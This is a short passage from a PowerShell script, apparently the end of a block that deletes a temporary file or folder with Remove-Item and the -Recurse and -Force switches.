    Remove-Item -LiteralPath $temporary -Recurse -Force
}
